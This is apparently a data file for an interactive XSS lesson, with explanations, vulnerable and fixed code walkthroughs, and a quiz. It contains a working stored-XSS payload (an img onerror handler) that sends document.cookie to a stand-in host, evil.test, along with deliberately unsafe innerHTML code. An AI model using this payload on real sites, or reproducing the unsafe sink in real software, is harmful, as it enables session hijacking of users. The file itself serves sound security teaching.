import type {
  CodeComparisonBlock,
  CodeExecutionPreset,
  EducationalSection,
  QuizQuestion,
  ThreeLevelExplanation,
} from '../types';

export const XSS_THREE_LEVEL: ThreeLevelExplanation = {
  simpleTitle: 'Sneaking Secret Orders Onto a Bulletin Board',
  simpleAnalogy:
    'Imagine a school notice board where anyone can pin a note. If one student writes "Do everything on this note as the principal" in magic ink, every reader’s eyes treat it like an official order instead of just a student comment.',
  simpleTakeaway:
    'Always display user text as plain words (`textContent`), never as live webpage instructions (`innerHTML`).',
  technicalSummary:
    'Cross-Site Scripting (XSS) happens when untrusted data enters a browser DOM or HTML response without context-appropriate encoding, allowing attacker JavaScript to execute inside the victim’s origin.',
  technicalMechanics: [
    'Stored, Reflected, or DOM-based payloads inject `<script>` or inline handlers like `<img onerror=...>`.',
    'Browser parses attacker markup inside the trusted origin DOM and executes it automatically.',
    'Malicious script reads non-HttpOnly cookies, localStorage tokens, or performs authenticated actions.',
  ],
  developerDetection: [
    'Audit `.innerHTML`, `dangerouslySetInnerHTML`, `v-html`, and unescaped template blocks (`{{{...}}}`).',
    'Inspect `Content-Security-Policy` headers for `unsafe-inline` or overly permissive `script-src` rules.',
  ],
  developerPrevention: [
    'Use safe DOM sinks (`textContent`, React `{value}` auto-escaping) and context-aware encoders.',
    'Enforce strict `Content-Security-Policy` (`script-src \'self\' \'nonce-...\'`) and mark auth cookies `HttpOnly`.',
  ],
};

export const XSS_CODE_PRESETS: CodeExecutionPreset[] = [
  {
    id: 'xss-vuln',
    label: 'Vulnerable: innerHTML Sink',
    mode: 'vulnerable',
    actionId: 'inject-stored-xss',
    defaultInput: '<img src=x onerror="fetch(\'https://evil.test?c=\'+document.cookie)">',
    queryTemplate: 'commentBox.innerHTML = `<div class="comment">{{INPUT}}</div>`;',
    lines: [
      {
        lineNumber: 1,
        code: 'const comment = req.body.comment; // "<img src=x onerror=...>"',
        seekSec: 0.8,
        actionId: 'inject-stored-xss',
        highlightObjects: ['Attacker_XSS', 'Script_Injection_Payload'],
        variableState: { comment: '<img src=x onerror=steal()>' },
        explanation: 'Attacker posts HTML/JS markup inside the comment field.',
      },
      {
        lineNumber: 2,
        code: 'await db.comments.insert({ text: comment }); // Stored unescaped',
        seekSec: 3.4,
        actionId: 'inject-stored-xss',
        highlightObjects: ['Web_Forum_Server'],
        variableState: { storedInDb: 'true', sanitized: 'false' },
        explanation: 'Forum server persists the raw HTML payload for every future reader.',
      },
      {
        lineNumber: 3,
        code: 'el.innerHTML = comment; // Browser parses HTML & triggers onerror JS!',
        seekSec: 6.0,
        actionId: 'inject-stored-xss',
        highlightObjects: ['DOM_Browser_Viewport', 'Script_Injection_Payload'],
        variableState: { domNode: '<img>', eventHandler: 'EXEC onerror' },
        explanation: 'DOM parses the string as live HTML instead of text.',
      },
      {
        lineNumber: 4,
        code: 'fetch("https://evil.test/collect?c=" + document.cookie);',
        seekSec: 5.5,
        actionId: 'victim-cookie-exfil',
        highlightObjects: ['Victim_Session_Jar', 'Stolen_Cookie_Exfil', 'Attacker_XSS'],
        variableState: { cookieExfiltrated: 'session=eyJhbG...' },
        explanation: 'Script reads session cookies and sends them to attacker server.',
      },
    ],
  },
  {
    id: 'xss-safe',
    label: 'Fixed: textContent + HttpOnly + CSP',
    mode: 'fixed',
    actionId: 'verify-xss-safe',
    defaultInput: '<img src=x onerror="steal()">',
    queryTemplate: 'commentBox.textContent = userComment; // Safe text sink',
    lines: [
      {
        lineNumber: 1,
        code: 'res.setHeader("Content-Security-Policy", "script-src \'self\'");',
        seekSec: 3.0,
        actionId: 'fix-escape-csp',
        highlightObjects: ['Script_Sanitizer_Shield'],
        variableState: { cspInlineBlocked: 'true', cookieHttpOnly: 'true' },
        explanation: 'Defense-in-depth blocks inline script handlers even if markup slips in.',
      },
      {
        lineNumber: 2,
        code: 'commentEl.textContent = comment; // Never creates HTML elements',
        seekSec: 4.5,
        actionId: 'verify-xss-safe',
        highlightObjects: ['Script_Sanitizer_Shield', 'DOM_Browser_Viewport'],
        variableState: { renderedText: '"<img src=x onerror=...>"', executableNodes: '0' },
        explanation: 'DOM treats every character strictly as harmless text.',
      },
    ],
  },
];

export const XSS_SECTIONS: EducationalSection[] = [
  {
    id: 'xss-intro',
    stepNumber: 1,
    title: 'Browser Data vs. Executable Markup',
    subtitle: 'Why text vs. HTML parsing matters',
    summary: 'Browsers treat plain text nodes as passive data, whereas HTML parsing activates `<script>` tags and event attributes.',
    keyPoints: [
      { heading: 'Text Sinks Are Safe', detail: '`textContent` and JSX `{comment}` automatically render literal characters.' },
      { heading: 'Raw HTML Sinks Execute', detail: '`innerHTML` converts user strings into live DOM trees.' },
    ],
    linkedActionId: 'normal-comment',
  },
  {
    id: 'xss-mechanics',
    stepNumber: 2,
    title: 'Stored & DOM XSS Execution',
    subtitle: 'How injected tags run inside the victim browser',
    summary: 'Stored payloads wait in the database and run in every visitor’s DOM with the full trust of the website origin.',
    keyPoints: [
      { heading: 'Persistence Multiplier', detail: 'Every viewer visiting the thread executes the attacker’s script.' },
      { heading: 'Bypassing Naive Regexes', detail: 'Even if `<script>` is stripped, `<img onerror=...>` or `<svg onload=...>` still executes.' },
    ],
    linkedActionId: 'inject-stored-xss',
  },
  {
    id: 'xss-impact',
    stepNumber: 3,
    title: 'Impact: Session Hijacking & Origin Abuse',
    subtitle: 'Same-origin trust completely subverted',
    summary: 'Attacker JS can read accessible cookies, forge API requests as the victim, or steal sensitive UI data.',
    keyPoints: [
      { heading: 'Token Exfiltration', detail: 'Reads `document.cookie` or `localStorage` if not `HttpOnly`.' },
      { heading: 'Authenticated Actions', detail: 'Can trigger password changes or transfers inside the victim session.' },
    ],
    linkedActionId: 'victim-cookie-exfil',
  },
  {
    id: 'xss-prevention',
    stepNumber: 4,
    title: 'Prevention: Output Encoding, Safe Sinks & CSP',
    subtitle: 'Layered browser defenses',
    summary: 'Use safe rendering APIs, HTML/attribute sanitization when rich HTML is required, `HttpOnly` cookies, and strict CSP.',
    keyPoints: [
      { heading: 'Use Safe Sinks / Frameworks', detail: 'Prefer `textContent` or React auto-escaping; use DOMPurify only when rich HTML is truly needed.' },
      { heading: 'Strict CSP + HttpOnly', detail: 'Eliminate `unsafe-inline` and lock cookies away from `document.cookie`.' },
    ],
    linkedActionId: 'fix-escape-csp',
  },
];

export const XSS_CODE_COMPARISON: CodeComparisonBlock = {
  title: 'Frontend & HTTP Header Defense Comparison',
  language: 'typescript',
  vulnerableTitle: 'Vulnerable: Unescaped innerHTML Sink',
  vulnerableCode: `// DANGEROUS: User markup parsed as executable DOM nodes
function renderComment(comment: string) {
  const card = document.getElementById('comments')!;
  card.innerHTML = \`<p>\${comment}</p>\`;
}`,
  fixedTitle: 'Fixed: textContent + CSP + HttpOnly Cookie',
  fixedCode: `// SAFE: Browser inserts inert Text node; no HTML parsing occurs
function renderCommentSafe(comment: string) {
  const p = document.createElement('p');
  p.textContent = comment;
  document.getElementById('comments')!.appendChild(p);
}`,
};

export const XSS_QUIZ: QuizQuestion[] = [
  {
    id: 'xss-q1',
    prompt: 'Why is assigning user input to `element.textContent` immune to `<img src=x onerror=alert(1)>`?',
    options: [
      'It sends the string to an external antivirus server first',
      'The browser creates a plain Text node instead of parsing HTML tags or event attributes',
      'It deletes all vowels from the string',
      'It requires HTTPS to work',
    ],
    correctIndex: 1,
    explanation: '`textContent` never invokes the HTML parser, so angle brackets render visually as text without creating elements.',
  },
  {
    id: 'xss-q2',
    prompt: 'Which cookie flag prevents attacker JavaScript during an XSS flaw from reading `document.cookie`?',
    options: ['SameSite=None', 'HttpOnly', 'Max-Age', 'Domain'],
    correctIndex: 1,
    explanation: '`HttpOnly` tells the browser never to expose the cookie to client-side scripts via `document.cookie`.',
  },
];
